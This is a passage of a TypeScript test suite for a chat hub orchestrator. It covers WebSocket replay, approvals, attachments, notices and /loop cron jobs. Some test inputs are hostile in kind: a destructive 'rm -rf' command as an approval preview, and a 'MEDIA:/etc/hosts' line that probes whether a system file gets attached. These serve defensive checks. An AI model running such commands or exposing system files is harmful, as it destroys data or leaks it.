      },
    });
    const reported: unknown[] = [];
    const handle = await startWsServer({
      port: 0,
      token,
      orchestrator: throwing as unknown as HubOrchestrator,
      db: h.db,
      onError: (err) => reported.push(err),
    });
    activeServers.push(handle);
    const base = handle.url;

    // Same strictness as the /ws replay: "12abc" / "5x" are not integers.
    const afterBad = await fetch(`${base}/api/messages?after=12abc`, { headers: authHeaders(token) });
    expect(afterBad.status).toBe(400);
    expect(((await afterBad.json()) as { error: string }).error).toBe("invalid_after");
    const limitBad = await fetch(`${base}/api/messages?limit=5x`, { headers: authHeaders(token) });
    expect(limitBad.status).toBe(400);
    expect(((await limitBad.json()) as { error: string }).error).toBe("invalid_limit");
    expect((await fetch(`${base}/api/messages?after=0&limit=5`, { headers: authHeaders(token) })).status).toBe(200);

    const ws = new WebSocket(`${base.replace("http://", "ws://")}/ws`, { headers: authHeaders(token) } as unknown as object);
    const frames: { type: string; error?: string }[] = [];
    ws.onmessage = (ev) => frames.push(JSON.parse(String(ev.data)) as (typeof frames)[number]);
    await new Promise<void>((resolve, reject) => {
      ws.onopen = () => resolve();
      ws.onerror = () => reject(new Error("websocket connection failed"));
    });
    ws.send(JSON.stringify({ type: "message", content: "x" }));
    ws.send(JSON.stringify({ type: "command", command: "/tasks" }));
    await pollUntil(() => frames.filter((frame) => frame.type === "error" && frame.error === "internal").length >= 2, 2000);
    expect(frames.filter((frame) => frame.type === "result")).toEqual([]);
    // The operator is not blind: each swallowed failure reached onError.
    expect(reported).toHaveLength(2);
    for (const err of reported) expect((err as Error).message).toBe("database is locked");
    ws.close();
    await handle.close();
  });

  test("hub dispatcher approval_needed events are forwarded to hub listeners", async () => {
    const delegated: { id: string; allow: boolean; source?: string }[] = [];
    const dispatcher = {
      resolveApproval: (id: string, allow: boolean, source?: string) => {
        delegated.push({ id, allow, source });
        return { ok: true } as const;
      },
    };
    const h = makeHarness([], { dispatcher });
    let previous: ((event: { type: string }) => void) | undefined;
    const dispatcherWithEvent = {
      ...dispatcher,
      get onEvent() {
        return previous;
      },
      set onEvent(fn: ((event: { type: string }) => void) | undefined) {
        previous = fn;
      },
    };
    void dispatcherWithEvent;
    // Simulate the orchestrator wrapping: construct via deps and emit through the wrapped listener.
    const wrapped = h.orch; // orchestrator already wrapped dispatcher.onEvent in the constructor
    // The wrap keeps the previous listener and re-emits approval_needed.
    const seen: HubEvent[] = [];
    h.orch.subscribe((event) => seen.push(event));
    // The wrapped onEvent now sits on the dispatcher object; call it manually.
    const onEvent = (dispatcher as { onEvent?: (event: { type: string; approval?: unknown }) => void }).onEvent;
    expect(typeof onEvent).toBe("function");
    onEvent?.({ type: "task_started" });
    onEvent?.({ type: "approval_needed", approval: { approvalId: "a_k1" } });
    expect(seen.filter((event) => event.type === "approval_needed")).toHaveLength(1);
    expect(wrapped.resolveApproval("a_k1", true, "cli")).toEqual({ ok: true });
    expect(delegated).toEqual([{ id: "a_k1", allow: true, source: "cli" }]);
  });

  test("emits approval_resolved for both hub approvals and KanbanDispatcher approvals without clobbering broker onResolved", async () => {
    const { KanbanDispatcher } = await import("../src/kanban/dispatcher");
    const db = openDatabase(":memory:");
    activeDb = db;
    const config = makeConfig();
    const dispatcher = new KanbanDispatcher({
      db,
      config,
      secrets: [SECRET],
      pipeline: async () => {},
    });
    const hookEvents: unknown[] = [];
    dispatcher.approvals.onResolved = (ev) => hookEvents.push(ev);

    const orch = new HubOrchestrator({
      db,
      config,
      secrets: [SECRET],
      runnerFactory: () => new FakeRunner([]),
      cwd: HUB_CWD,
      dispatcher,
    });
    orch.approvalBroker.onResolved = (ev) => hookEvents.push(ev);

    const events: HubEvent[] = [];
    orch.subscribe((event) => events.push(event));

    // Hub approval resolved with session scope
    const hubPending = orch.approvalBroker.register({
      taskId: null,
      title: "Run hub cmd",
      kind: "tool",
      preview: "ls",
    });
    expect(orch.resolveApproval(hubPending.approvalId, true, "cli", "session")).toMatchObject({ ok: true });

    // Kanban task approval denied via web
    const task = createTask(db, { title: "Task approval", projectSlug: "demo", workflow: "gated", body: "" });
    const kanbanPending = dispatcher.approvals.register({
      taskId: task.id,
      title: "Run worker cmd",
      kind: "tool",
      preview: "rm -rf /tmp/x",
    });
    expect(orch.resolveApproval(kanbanPending.approvalId, false, "web", "once")).toMatchObject({ ok: true });

    const resolvedEvents = events.filter((e) => e.type === "approval_resolved");
    expect(resolvedEvents).toEqual([
      {
        type: "approval_resolved",
        approvalId: hubPending.approvalId,
        allowed: true,
        resolvedBy: "cli",
        scope: "session",
        taskId: null,
      },
      {
        type: "approval_resolved",
        approvalId: kanbanPending.approvalId,
        allowed: false,
        resolvedBy: "web",
        scope: "once",
        taskId: task.id,
      },
    ]);
    // Both brokers' daemon-style `onResolved` hooks still fired too.
    expect(hookEvents).toHaveLength(2);
    await orch.stop();
  });

  // -----------------------------------------------------------------------
  // WS ?after=<id> replay: history + live merge without duplicates or gaps
  // -----------------------------------------------------------------------

  type WsFrame = {
    type: string;
    event?: { type: string; message?: { id: number; content: string; role: string } };
    after?: number;
    lastId?: number;
    error?: string;
  };

  /** A runner whose turns settle as cancelled: no assistant message is persisted. */
  const cancelledRunner: AgentRunner = {
    startSession: async (): Promise<StartSessionResult> => startResult("s_cancel"),
    loadSession: async (sessionId: string): Promise<StartSessionResult> => startResult(sessionId),
    sendPrompt: async (sessionId: string): Promise<AcpTurnResult> => ({
      sessionId,
      stopReason: "cancelled",
      text: "",
      cancelled: true,
    }),
    cancel: async () => {},
    closeSession: async () => {},
    close: async () => {},
  };

  function openReplaySocket(handle: WsServerHandle, query: string, token: string, frames: WsFrame[]): Promise<WebSocket> {
    return new Promise((resolve, reject) => {
      const ws = new WebSocket(`${handle.url.replace("http://", "ws://")}/ws${query}`, {
        headers: authHeaders(token),
      });
      ws.onmessage = (ev) => frames.push(JSON.parse(String(ev.data)) as WsFrame);
      ws.onopen = () => resolve(ws);
      ws.onerror = () => reject(new Error("websocket connection failed"));
    });
  }

  function messageIds(frames: WsFrame[]): number[] {
    return frames
      .filter((frame) => frame.type === "event" && frame.event?.type === "message")
      .map((frame) => frame.event!.message!.id);
  }

  test("ws upgrade rejects invalid ?after with 400 before upgrading", async () => {
    const h = makeHarness([]);
    const token = "test-daemon-token";
    const handle = await startWsServer({ port: 0, token, orchestrator: h.orch, db: h.db });
    activeServers.push(handle);
    for (const bad of ["abc", "-1"]) {
      const res = await fetch(`${handle.url}/ws?after=${bad}`, { headers: authHeaders(token) });
      expect(res.status).toBe(400);
      expect(await res.json()).toEqual({ error: "invalid_after" });
    }
    await handle.close();
  });

  test("ws ?after=<idA> replays exactly the newer messages once, then streams live", async () => {
    const h = makeHarness([], { runnerFactory: () => cancelledRunner });
    const token = "test-daemon-token";
    const handle = await startWsServer({ port: 0, token, orchestrator: h.orch, db: h.db });
    activeServers.push(handle);

    const rA = await h.orch.handleUserMessage("cli", "msg-A");
    const rB = await h.orch.handleUserMessage("cli", "msg-B");
    const idA = rA.messageId!;
    const idB = rB.messageId!;
    expect(idB).toBeGreaterThan(idA);

    const frames: WsFrame[] = [];
    const ws = await openReplaySocket(handle, `?after=${idA}`, token, frames);

    await pollUntil(() => frames.some((frame) => frame.type === "replay_done"), 2000);
    // Exactly one replayed message event: B (history, echoed despite cli source).
    const replayedFrames = frames.filter((frame) => frame.type === "event" && frame.event?.type === "message");
    expect(replayedFrames).toHaveLength(1);
    expect(replayedFrames[0]!.event!.message!.id).toBe(idB);
    expect(replayedFrames[0]!.event!.message!.content).toBe("msg-B");
    const done = frames.find((frame) => frame.type === "replay_done")!;
    expect(done.after).toBe(idA);
    expect(done.lastId).toBe(idB);

    // A message posted after the replay streams live exactly once (a non-cli
    // source: live cli user messages are same-source suppressed, as today).
    const rC = await h.orch.handleUserMessage("telegram", "msg-C");
    await pollUntil(() => messageIds(frames).includes(rC.messageId!), 2000);

    // No message id may appear twice across all frames.
    const ids = messageIds(frames);
    expect(ids).toEqual([idB, rC.messageId!]);
    expect(new Set(ids).size).toBe(ids.length);
    ws.close();
  });

  test("ws ?after=<idB> with nothing to replay stays silent and keeps live flow", async () => {
    const h = makeHarness([], { runnerFactory: () => cancelledRunner });
    const token = "test-daemon-token";
    const handle = await startWsServer({ port: 0, token, orchestrator: h.orch, db: h.db });
    activeServers.push(handle);

    const rA = await h.orch.handleUserMessage("cli", "only-A");
    const rB = await h.orch.handleUserMessage("cli", "only-B");
    const idB = rB.messageId!;

    // Nothing persisted beyond idB: zero message frames, lastId === idB.
    const frames: WsFrame[] = [];
    const ws = await openReplaySocket(handle, `?after=${idB}`, token, frames);
    await pollUntil(() => frames.some((frame) => frame.type === "replay_done"), 2000);
    expect(messageIds(frames)).toEqual([]);
    const done = frames.find((frame) => frame.type === "replay_done")!;
    expect(done.after).toBe(idB);
    expect(done.lastId).toBe(idB);

    // Live events still flow after an empty replay (non-cli source: live cli
    // user messages are same-source suppressed, as today).
    const rC = await h.orch.handleUserMessage("telegram", "only-C");
    await pollUntil(() => messageIds(frames).includes(rC.messageId!), 2000);
    expect(messageIds(frames)).toEqual([rC.messageId!]);
    ws.close();

    // after=0 is a valid replay request: everything persisted so far, once.
    const frames2: WsFrame[] = [];
    const ws2 = await openReplaySocket(handle, "?after=0", token, frames2);
    await pollUntil(() => frames2.some((frame) => frame.type === "replay_done"), 2000);
    expect(messageIds(frames2)).toEqual([rA.messageId!, idB, rC.messageId!]);
    const done2 = frames2.find((frame) => frame.type === "replay_done")!;
    expect(done2.after).toBe(0);
    expect(done2.lastId).toBe(rC.messageId);
    ws2.close();
  });

  test("createReplayMerger drops buffered message events at or below the replay watermark", async () => {
    const { createReplayMerger } = await import("../src/channels/ws-server");

    const stored = (id: number, content: string): {
      id: number;
      taskId: null;
      role: "assistant";
      source: "system";
      content: string;
      createdAt: number;
      attachments: never[];
    } => ({
      id,
      taskId: null,
      role: "assistant",
      source: "system",
      content,
      createdAt: 0,
      attachments: [],
    });
    const messageEvent = (id: number, content: string): HubEvent =>
      ({ type: "message", message: stored(id, content) }) as unknown as HubEvent;

    const merger = createReplayMerger(5);
    merger.buffer.push(messageEvent(3, "old-live"));
    merger.buffer.push({ type: "turn_started", turnId: 1, source: "cli" } as unknown as HubEvent);
    merger.buffer.push(messageEvent(6, "dup-of-replay"));
    merger.buffer.push(messageEvent(9, "fresh-live"));

    const { replayed, live } = merger.finish([stored(6, "replayed-6"), stored(8, "replayed-8")]);
    expect(replayed.map((m) => m.id)).toEqual([6, 8]);
    // Live buffer: non-message events kept in order, message id 6 (<= 8) dropped.
    expect(live.map((event) => (event.type === "message" ? event.message.id : event.type))).toEqual([
      "turn_started",
      9,
    ]);
    expect(merger.buffer).toHaveLength(0); // buffer drained by finish

    // Empty replay: the watermark falls back to `after` itself.
    const empty = createReplayMerger(10);
    empty.buffer.push(messageEvent(10, "at-watermark"));
    empty.buffer.push(messageEvent(11, "after-watermark"));
    const { replayed: noReplay, live: liveAfter } = empty.finish([]);
    expect(noReplay).toEqual([]);
    expect(liveAfter.map((event) => (event.type === "message" ? event.message.id : event.type))).toEqual([11]);
  });
});

// ---------------------------------------------------------------------------
// Media: attachments and MEDIA: directives (Task 19, chat-ops spec §3.2/§3.6)
// ---------------------------------------------------------------------------

describe("media: attachments and MEDIA: directives", () => {
  const mediaTempDirs: string[] = [];
  afterEach(() => {
    for (const dir of mediaTempDirs.splice(0)) rmSync(dir, { recursive: true, force: true });
  });

  /** A real 1 KB file on disk so bytes/mime in the turn text are real. */
  function makeFile(name: string): string {
    const dir = mkdtempSync(join(tmpdir(), "herald-media-"));
    mediaTempDirs.push(dir);
    const filePath = join(dir, name);
    writeFileSync(filePath, Buffer.alloc(1024, 1));
    return filePath;
  }

  function imageAttachment(filePath: string): Attachment {
    return { path: filePath, kind: "image", mimeType: "image/png", bytes: 1024, name: filePath.split("/").pop()! };
  }

  function userMessageEvent(events: HubEvent[]): Extract<HubEvent, { type: "message" }> {
    const event = events.find(
      (candidate): candidate is Extract<HubEvent, { type: "message" }> =>
        candidate.type === "message" && candidate.message.role === "user",
    );
    expect(event).toBeDefined();
    return event!;
  }

  function systemMessageEvent(events: HubEvent[]): Extract<HubEvent, { type: "message" }> {
    const event = events.find(
      (candidate): candidate is Extract<HubEvent, { type: "message" }> =>
        candidate.type === "message" && candidate.message.role === "system",
    );
    expect(event).toBeDefined();
    return event!;
  }

  function assistantMessageEvent(events: HubEvent[]): Extract<HubEvent, { type: "message" }> {
    const event = events.find(
      (candidate): candidate is Extract<HubEvent, { type: "message" }> =>
        candidate.type === "message" && candidate.message.role === "assistant",
    );
    expect(event).toBeDefined();
    return event!;
  }

  function completedEvent(events: HubEvent[]): Extract<HubEvent, { type: "turn_completed" }> {
    const event = events.find(
      (candidate): candidate is Extract<HubEvent, { type: "turn_completed" }> =>
        candidate.type === "turn_completed" && candidate.cancelled === false,
    );
    expect(event).toBeDefined();
    return event!;
  }

  test("attachments are persisted, mirrored with files, and listed in the turn text (no image block without the capability)", async () => {
    const h = makeHarness([{ text: "It looks fine." }]);
    const png = makeFile("p.png");
    const res = await h.orch.handleUserMessage("cli", "what is this?", [imageAttachment(png)]);
    expect(res.ok).toBe(true);

    const row = h.db
      .query<{ content: string; attachments_json: string }, []>("SELECT content, attachments_json FROM messages WHERE role = 'user'")
      .get();
    expect(row!.content).toBe("what is this?");
    expect(JSON.parse(row!.attachments_json)).toEqual([
      { path: png, kind: "image", mimeType: "image/png", bytes: 1024, name: "p.png" },
    ]);

    const message = userMessageEvent(h.events);
    expect(message.files).toEqual([png]);

    await h.orch.idle();
    const prompt = h.runner.prompts[0]!.prompt;
    expect(Array.isArray(prompt)).toBe(true);
    const blocks = prompt as PromptBlock[];
    expect(blocks).toHaveLength(1); // no image block: promptCapabilities defaults to {}
    expect(blocks[0]!.type).toBe("text");
    expect((blocks[0] as { type: "text"; text: string }).text).toBe(
      `what is this?\n\nAttachments saved to disk (open them with your file tools):\n- ${png} (image/png, 1 KB)`,
    );
  }, 5000);

  test("with promptCapabilities.image the image attachment becomes an image block; documents never do", async () => {
    const h = makeHarness([{ text: "got it" }], {}, { promptCapabilities: { image: true } });
    const png = makeFile("p.png");
    const doc = makeFile("notes.txt");
    await h.orch.handleUserMessage("cli", "look", [
      imageAttachment(png),
      { path: doc, kind: "document", mimeType: "application/octet-stream", bytes: 1024, name: "notes.txt" },
    ]);
    await h.orch.idle();

    const blocks = h.runner.prompts[0]!.prompt as PromptBlock[];
    expect(blocks).toHaveLength(2);
    expect(blocks[0]).toEqual({
      type: "text",
      text: `look\n\nAttachments saved to disk (open them with your file tools):\n- ${png} (image/png, 1 KB)\n- ${doc} (application/octet-stream, 1 KB)`,
    });
    expect(blocks[1]).toEqual({ type: "image", path: png });
  }, 5000);

  test("a message without attachments still sends a plain string prompt", async () => {
    const h = makeHarness([{ text: "pong" }], {}, { promptCapabilities: { image: true } });
    await h.orch.handleUserMessage("cli", "ping");
    await h.orch.idle();
    const prompt = h.runner.prompts[0]!.prompt;
    expect(typeof prompt).toBe("string");
    expect(prompt).toBe("ping");
  }, 5000);

  test("an empty text with an attachment is accepted; empty text without one is not", async () => {
    const h = makeHarness([{ text: "ok" }]);
    const png = makeFile("p.png");
    const withFile = await h.orch.handleUserMessage("cli", "", [imageAttachment(png)]);
    expect(withFile.ok).toBe(true);
    expect(withFile.queued).toBe(1);
    await h.orch.idle();
    // /attach-style turn: the notice alone is the turn text.
    const blocks = h.runner.prompts[0]!.prompt as PromptBlock[];
    expect((blocks[0] as { type: "text"; text: string }).text).toBe(
      `Attachments saved to disk (open them with your file tools):\n- ${png} (image/png, 1 KB)`,
    );

    const empty = await h.orch.handleUserMessage("cli", "   ");
    expect(empty).toEqual({ ok: false, reason: "empty" });
  }, 5000);

  test("the assistant's MEDIA: directive is parsed, persisted as 📎, and carried on message + turn_completed", async () => {
    const png = makeFile("shot.png");
    const h = makeHarness([{ text: `Here.\nMEDIA:${png}` }]);
    await h.orch.handleUserMessage("cli", "send it");
    await h.orch.idle();

    const assistant = h.db.query<{ content: string }, []>("SELECT content FROM messages WHERE role = 'assistant'").get();
    expect(assistant!.content).toBe(`Here.\n📎 ${png}`);

    expect(assistantMessageEvent(h.events).files).toEqual([png]);
    const completed = completedEvent(h.events);
    expect(completed.files).toEqual([png]);
    // Channels' trailing-dedupe relies on turn_completed.text being the
    // persisted content string.
    expect(completed.text).toBe(assistant!.content);
  }, 5000);

  test("an invalid MEDIA: directive stays verbatim in the content and carries no files", async () => {
    const missing = "/nonexistent/herald-media/shot.png";
    const h = makeHarness([{ text: `Here.\nMEDIA:${missing}` }]);
    await h.orch.handleUserMessage("cli", "send it");
    await h.orch.idle();

    const assistant = h.db.query<{ content: string }, []>("SELECT content FROM messages WHERE role = 'assistant'").get();
    expect(assistant!.content).toBe(`Here.\nMEDIA:${missing}`);
    expect(assistantMessageEvent(h.events).files).toBeUndefined();
    expect(completedEvent(h.events).files).toBeUndefined();
  }, 5000);

  test("postSystemMessage with media:true applies telegram.maxAttachmentBytes like assistant finals", () => {
    const png = makeFile("shot.png"); // 1 KB, above the 10-byte limit below
    const config = makeConfig();
    const h = makeHarness([], { config: { ...config, telegram: { ...config.telegram, maxAttachmentBytes: 10 } } });

    h.orch.postSystemMessage(`Report ready.\nMEDIA:${png}`, { media: true });
    const event = systemMessageEvent(h.events);
    expect(event.message.content).toBe(`Report ready.\nMEDIA:${png}`);
    expect("files" in event).toBe(false);
  });

  test("postSystemMessage honours MEDIA: only with media:true; plain calls keep the text and no files key", () => {
    const png = makeFile("shot.png");
    const h = makeHarness([]);

    h.orch.postSystemMessage(`MEDIA:${png}`, { media: true });
    const withMedia = systemMessageEvent(h.events);
    expect(withMedia.message.content).toBe(`📎 ${png}`);
    expect(withMedia.files).toEqual([png]);

    // Script output / herald send / task notices call WITHOUT media: the
    // directive line stays plain text and the event carries no files at all.
    h.orch.postSystemMessage(`MEDIA:${png}`);
    const plain = h.events.filter(
      (candidate): candidate is Extract<HubEvent, { type: "message" }> => candidate.type === "message",
    )[1]!;
    expect(plain.message.content).toBe(`MEDIA:${png}`);
    expect("files" in plain).toBe(false);
  }, 5000);
});

describe("postSystemMessage / publishMessage", () => {
  test("postSystemMessage excludeSource skips matching listeners while delivering to others and unscoped listeners", () => {
    const h = makeHarness([]);
    const cliSeen: HubEvent[] = [];
    const telSeen: HubEvent[] = [];
    const unscopedSeen: HubEvent[] = [];
    h.orch.subscribe((event) => cliSeen.push(event), { source: "cli" });
    h.orch.subscribe((event) => telSeen.push(event), { source: "telegram" });
    h.orch.subscribe((event) => unscopedSeen.push(event));

    h.orch.postSystemMessage(`Blocked token=${SECRET}`, { excludeSource: "telegram" });
    expect(messageEvents(cliSeen).map((m) => m.content)).toEqual(["Blocked token=[REDACTED]"]);
    expect(messageEvents(unscopedSeen).map((m) => m.content)).toEqual(["Blocked token=[REDACTED]"]);
    expect(messageEvents(telSeen)).toHaveLength(0);

    // Without excludeSource, every listener receives the message.
    h.orch.postSystemMessage("Broadcast notice");
    expect(messageEvents(cliSeen).map((m) => m.content)).toEqual(["Blocked token=[REDACTED]", "Broadcast notice"]);
    expect(messageEvents(unscopedSeen).map((m) => m.content)).toEqual(["Blocked token=[REDACTED]", "Broadcast notice"]);
    expect(messageEvents(telSeen).map((m) => m.content)).toEqual(["Broadcast notice"]);
  });

  test("publishMessage emits an already-persisted message without inserting a second DB row", () => {
    const h = makeHarness([]);
    const cliSeen: HubEvent[] = [];
    const telSeen: HubEvent[] = [];
    h.orch.subscribe((event) => cliSeen.push(event), { source: "cli" });
    h.orch.subscribe((event) => telSeen.push(event), { source: "telegram" });

    const persisted = appendMessage(h.db, { taskId: null, role: "assistant", source: "system", content: "Already saved" });
    const countBefore = (h.db.query("SELECT COUNT(*) as n FROM messages").get() as { n: number }).n;

    h.orch.publishMessage(persisted);
    expect(messageEvents(cliSeen).map((m) => m.id)).toEqual([persisted.id]);
    expect(messageEvents(telSeen).map((m) => m.id)).toEqual([persisted.id]);
    expect((h.db.query("SELECT COUNT(*) as n FROM messages").get() as { n: number }).n).toBe(countBefore);

    h.orch.publishMessage(persisted, "telegram");
    expect(messageEvents(cliSeen).map((m) => m.id)).toEqual([persisted.id, persisted.id]);
    expect(messageEvents(telSeen).map((m) => m.id)).toEqual([persisted.id]);
    expect((h.db.query("SELECT COUNT(*) as n FROM messages").get() as { n: number }).n).toBe(countBefore);
  });
});

describe("ws server POST /api/notice (chat-ops spec §4.2)", () => {
  test("GET is 405 with auth and 401 without", async () => {
    const h = makeHarness([]);
    const token = "test-daemon-token";
    const handle = await startWsServer({ port: 0, token, orchestrator: h.orch, db: h.db });
    activeServers.push(handle);
    const base = handle.url;
    expect((await fetch(`${base}/api/notice`)).status).toBe(401);
    expect((await fetch(`${base}/api/notice`, { headers: authHeaders(token) })).status).toBe(405);
  });

  test("invalid JSON and invalid bodies are rejected with 400", async () => {
    const h = makeHarness([]);
    const token = "test-daemon-token";
    const handle = await startWsServer({ port: 0, token, orchestrator: h.orch, db: h.db });
    activeServers.push(handle);
    const base = handle.url;
    const post = (body: string): Promise<Response> =>
      fetch(`${base}/api/notice`, { method: "POST", headers: { ...authHeaders(token), "content-type": "application/json" }, body });
    const badJson = await post("{nope");
    expect(badJson.status).toBe(400);
    expect(((await badJson.json()) as { error: string }).error).toBe("invalid_json");
    for (const body of ["{}", "null", JSON.stringify({ text: "" }), JSON.stringify({ text: "   " }), JSON.stringify({ text: 42 })]) {
      const res = await post(body);
      expect(res.status).toBe(400);
      expect(((await res.json()) as { error: string }).error).toBe("invalid_body");
    }
  });

  test("a valid notice is persisted synchronously without a model turn and emits a message event", async () => {
    const h = makeHarness([{ text: "model reply" }]);
    const token = "test-daemon-token";
    const handle = await startWsServer({ port: 0, token, orchestrator: h.orch, db: h.db });
    activeServers.push(handle);
    const base = handle.url;

    const post = await fetch(`${base}/api/notice`, {
      method: "POST",
      headers: { ...authHeaders(token), "content-type": "application/json" },
      body: JSON.stringify({ text: "deploy done" }),
    });
    expect(post.status).toBe(200);
    const body = (await post.json()) as { ok: boolean; messageId: number };
    expect(body.ok).toBe(true);
    expect(typeof body.messageId).toBe("number");

    const row = h.db
      .query<{ role: string; source: string; content: string }, [number]>(
        "SELECT role, source, content FROM messages WHERE id = ?",
      )
      .get(body.messageId);
    expect(row?.role).toBe("system");
    expect(row?.source).toBe("system");
    expect(row?.content).toBe("deploy done");

    // No model turn: the fake runner was never asked for a session.
    expect(h.runner.startCalls).toHaveLength(0);
    // A subscriber received the message event.
    const event = await waitForEvent(h.events, "message");
    expect(event.type === "message" ? event.message.content : undefined).toBe("deploy done");
    expect((event as { files?: unknown }).files).toBeUndefined();
  });

  test("MEDIA: lines stay literal and no files are attached", async () => {
    const h = makeHarness([]);
    const token = "test-daemon-token";
    const handle = await startWsServer({ port: 0, token, orchestrator: h.orch, db: h.db });
    activeServers.push(handle);
    const base = handle.url;
    const post = await fetch(`${base}/api/notice`, {
      method: "POST",
      headers: { ...authHeaders(token), "content-type": "application/json" },
      body: JSON.stringify({ text: "done MEDIA:/etc/hosts" }),
    });
    expect(post.status).toBe(200);
    const body = (await post.json()) as { messageId: number };
    const row = h.db
      .query<{ content: string }, [number]>("SELECT content FROM messages WHERE id = ?")
      .get(body.messageId);
    expect(row?.content).toContain("MEDIA:/etc/hosts");
    const event = await waitForEvent(h.events, "message");
    expect((event as { files?: unknown }).files).toBeUndefined();
  });
});

// ---------------------------------------------------------------------------
// /loop (Task 21, chat-ops spec §5.3) — end to end with a fake CronControl
// ---------------------------------------------------------------------------

/** In-memory CronControl: records every call, mirrors the daemon's contract, never touches disk. */
function fakeCronControl(initial: CronJobDefinition[] = []): {
  control: CronControl;
  added: CronJobInput[];
  reloadCalls: CronJobDefinition[][];
  reloadOutcome: CronReloadOutcome;
  /** When set, `add` is rejected with these problems (no job, no reload). */
  addResult: Extract<CronJobBuildResult, { ok: false }> | null;
  jobs: CronJobDefinition[];
} {
  // One mutable handle: the closures below read the same fields the test sets.
  const handle = {
    control: null as unknown as CronControl,
    added: [] as CronJobInput[],
    reloadCalls: [] as CronJobDefinition[][],
    reloadOutcome: { ok: true, count: 0 } as CronReloadOutcome,
    addResult: null as Extract<CronJobBuildResult, { ok: false }> | null,
    jobs: [...initial] as CronJobDefinition[],
  };
  handle.control = {
    add(input) {
      handle.added.push(input);
      if (handle.addResult !== null) return { ok: false, problems: handle.addResult.problems };
      const seconds = parseInterval(input.interval ?? "") ?? 0;
      const job: CronJobDefinition = { id: input.id, intervalSec: seconds, prompt: input.prompt ?? "" };
      handle.jobs.push(job);
      handle.reloadCalls.push([...handle.jobs]);
      return { ok: true, job, reload: handle.reloadOutcome };
    },
    remove(id) {
      const index = handle.jobs.findIndex((job) => job.id === id);
      if (index < 0) return { removed: false, reload: null };
      handle.jobs.splice(index, 1);
      handle.reloadCalls.push([...handle.jobs]);
      return { removed: true, reload: handle.reloadOutcome };
    },
    list() {
      return handle.jobs.map((job) => ({ job, state: null }));
    },
  };
  return handle;
}

describe("/loop (chat-ops spec §5.3)", () => {
  test("loopSlug keeps whole lowercase words (≤ 32 chars, max four) and falls back to run", () => {
    expect(loopSlug("Check the Deploy Channel and summarize anything new.")).toBe("check-the-deploy-channel");
    expect(loopSlug("Supercalifragilisticexpialidocious-and-more-words")).toBe("supercalifragilisticexpialidocious".slice(0, 32));
    expect(loopSlug("Привет, как дела?")).toBe("run");
    expect(loopSlug("!!!")).toBe("run");
    expect(loopSlug("")).toBe("run");
    expect(nextLoopId("a", new Set())).toBe("loop-a-1");
    expect(nextLoopId("a", new Set(["loop-a-1", "loop-a-2"]))).toBe("loop-a-3");
    expect(CRON_JOB_ID_PATTERN.test(nextLoopId(loopSlug("Check the deploy! 100%"), new Set()))).toBe(true);
  });

  test("bare /loop prints the usage, nothing is created", async () => {
    const fake = fakeCronControl();
    const h = makeHarness([], { cron: fake.control });
    const res = await h.orch.handleCommand("cli", "/loop");
    expect(res).toEqual({ ok: false, command: "loop", text: LOOP_USAGE, reason: "empty" });
    expect(messageEvents(h.events).some((message) => message.content === LOOP_USAGE)).toBe(true);
    expect(fake.added).toEqual([]);
  });

  test("/loop <interval> <text…> adds loop-<slug>-<n> with intervalSec + prompt and answers 🔁", async () => {
    const fake = fakeCronControl();
    const h = makeHarness([], { cron: fake.control });
    const text = "Check the deploy channel and summarize anything new.";
    const res = await h.orch.handleCommand("telegram", "/LOOP 10m " + text);
    expect(res).toEqual({
      ok: true,
      command: "loop",
      text: `🔁 loop-check-the-deploy-channel-1: every 10m — "${text}"\nstop with /loop stop loop-check-the-deploy-channel-1`,
    });
    expect(fake.added).toEqual([{ id: "loop-check-the-deploy-channel-1", interval: "10m", prompt: text }]);
    expect(fake.jobs).toEqual([{ id: "loop-check-the-deploy-channel-1", intervalSec: 600, prompt: text }]);
    expect(fake.reloadCalls).toHaveLength(1);
    expect(messageEvents(h.events).some((message) => message.content === res.text)).toBe(true);
    // The same text again -> the next free number, never a duplicate id.
    const again = await h.orch.handleCommand("cli", "/loop 2h " + text);
    expect(again.ok).toBe(true);
    expect(fake.added[1]!.id).toBe("loop-check-the-deploy-channel-2");
    expect(fake.added[1]!.interval).toBe("2h");
    expect(again.text).toContain("🔁 loop-check-the-deploy-channel-2: every 2h — ");
  });

  test("a secret in the loop text is redacted from the reply, the job keeps the user's text", async () => {
    const fake = fakeCronControl();
    const h = makeHarness([], { cron: fake.control });
    const res = await h.orch.handleCommand("cli", `/loop 1d ping ${SECRET} now`);
    expect(res.ok).toBe(true);
    expect(res.text).not.toContain(SECRET);
    expect(res.text).toContain("[REDACTED]");
    expect(fake.added[0]!.prompt).toBe(`ping ${SECRET} now`);
  });

  test("an invalid interval or a missing text prints ⚠️ + the usage and creates nothing", async () => {
    const fake = fakeCronControl();
    const h = makeHarness([], { cron: fake.control });
    const bad = await h.orch.handleCommand("cli", "/loop 5w do it");
    expect(bad).toEqual({ ok: false, command: "loop", text: `⚠️ invalid interval "5w" — use 30s, 10m, 2h or 1d\n${LOOP_USAGE}`, reason: "invalid" });
    const bare = await h.orch.handleCommand("cli", "/loop 10m");
    expect(bare).toEqual({ ok: false, command: "loop", text: `⚠️ missing text after the interval "10m"\n${LOOP_USAGE}`, reason: "empty" });
    const noId = await h.orch.handleCommand("cli", "/loop stop");
    expect(noId).toEqual({ ok: false, command: "loop", text: LOOP_USAGE, reason: "empty" });
    expect(fake.added).toEqual([]);
  });

  test("/loop stop <id> removes the job; an unknown id answers not_found", async () => {
    const fake = fakeCronControl();
    const h = makeHarness([], { cron: fake.control });
    await h.orch.handleCommand("cli", "/loop 30s tick");
    const stopped = await h.orch.handleCommand("cli", "/loop stop loop-tick-1");
    expect(stopped).toEqual({ ok: true, command: "loop", text: "🔁 stopped loop-tick-1" });
    expect(fake.jobs).toEqual([]);
    const unknown = await h.orch.handleCommand("cli", "/loop stop loop-tick-1");
    expect(unknown).toEqual({ ok: false, command: "loop", text: "Unknown loop job: loop-tick-1", reason: "not_found" });
  });

  test("/loop list shows only loop-* jobs with cadence, paused, last status and next run", async () => {
    const fake = fakeCronControl([
      { id: "nightly", intervalSec: 60, prompt: "not a loop" },
      { id: "loop-alpha-1", intervalSec: 600, prompt: "alpha" },
      { id: "loop-beta-2", intervalSec: 86400, prompt: "beta", paused: true },
    ]);
    const h = makeHarness([], { cron: fake.control });
    const res = await h.orch.handleCommand("cli", "/loop list");
    expect(res.ok).toBe(true);
    expect(res.text).toBe(
      [
        'loop-alpha-1  every 10m  last=never  next=-  — "alpha"',
        'loop-beta-2  every 1d [paused]  last=never  next=-  — "beta"',
      ].join("\n"),
    );
    const empty = fakeCronControl([{ id: "nightly", intervalSec: 60, prompt: "not a loop" }]);
